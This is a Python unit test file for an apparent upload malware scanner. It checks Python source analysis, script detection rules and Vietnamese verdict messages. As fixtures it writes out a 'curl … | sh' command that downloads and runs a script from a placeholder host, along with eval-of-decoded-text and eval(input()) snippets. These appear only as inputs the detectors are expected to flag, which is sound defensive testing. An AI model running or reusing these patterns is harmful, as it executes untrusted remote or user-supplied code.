from pathlib import Path
from tempfile import TemporaryDirectory
from unittest import TestCase
from unittest.mock import patch

from llm_review import evidence_context
from python_scan import MAX_SOURCE_BYTES, scan_python, source_language
from scan_outcomes import detection_answer, review_gap
from scan_service import check_upload
from yara_scan import match_content


class PythonScanTests(TestCase):
    def test_source_observations_reach_the_review_without_a_malware_warning(self):
        data = b"from getpass import getpass as prompt\nfrom urllib.request import Request\nprompt()\nRequest('https://example.invalid')\n"
        with (
            TemporaryDirectory() as directory,
            patch("scan_service.scan_with_clamav", return_value=({"status": "clear", "signature": None}, {})),
            patch("scan_service.generate_report", return_value=(None, "")),
        ):
            result = check_upload(data, db_path=Path(directory) / "entries.sqlite3", filename="fixture.py")
        self.assertEqual(result["python"]["status"], "completed")
        self.assertEqual([item["line"] for item in result["python"]["observations"]], [3, 4])
        self.assertEqual(detection_answer(result)[:2], ("success", "Chưa phát hiện mã độc"))
        self.assertIn("Chưa quan sát tệp khi chạy", review_gap(result))
        context = evidence_context(result)
        self.assertEqual(context.finding_sources, {"PYTHON"})
        self.assertNotIn("example.invalid", str(context.facts))

    def test_dynamic_input_is_reported_but_comments_and_shadowed_calls_are_ignored(self):
        self.assertEqual(scan_python(b"eval(input())")["status"], "suspicious")
        self.assertEqual(scan_python(b"# eval(input())\nprint('hello')")["status"], "completed")
        self.assertEqual(scan_python(b"def eval(value): return value\neval(input())")["status"], "completed")

    def test_invalid_or_oversize_python_is_partial(self):
        for data in (b"def", b"#" * (MAX_SOURCE_BYTES + 1)):
            with self.subTest(length=len(data)):
                source_result = scan_python(data)
                result = {"status": "no_match", "antivirus": {"status": "clear"}, "pe_state": "unsupported",
                          "source_language": "Python", "python": source_result}
                level, title, reason = detection_answer(result)
                self.assertEqual((level, title), ("warning", "Quét chưa đầy đủ"))
                self.assertIn(source_result["detail"], reason)

    def test_other_scripts_use_general_rules_in_the_same_scan(self):
        self.assertEqual(source_language("demo.js", b"// example"), "JavaScript")
        self.assertEqual(source_language("demo", b"#!/usr/bin/env python3"), "Python")
        for data, rule in (
            (b"eval(atob('QQ=='))", "Script_JavaScript_Eval_Decoded_Text"),
            (b"curl https://example.invalid/script | sh\n", "Script_Shell_Download_To_Interpreter"),
        ):
            with self.subTest(rule=rule):
                self.assertIn(rule, {item.rule for item in match_content(data, data=data)})
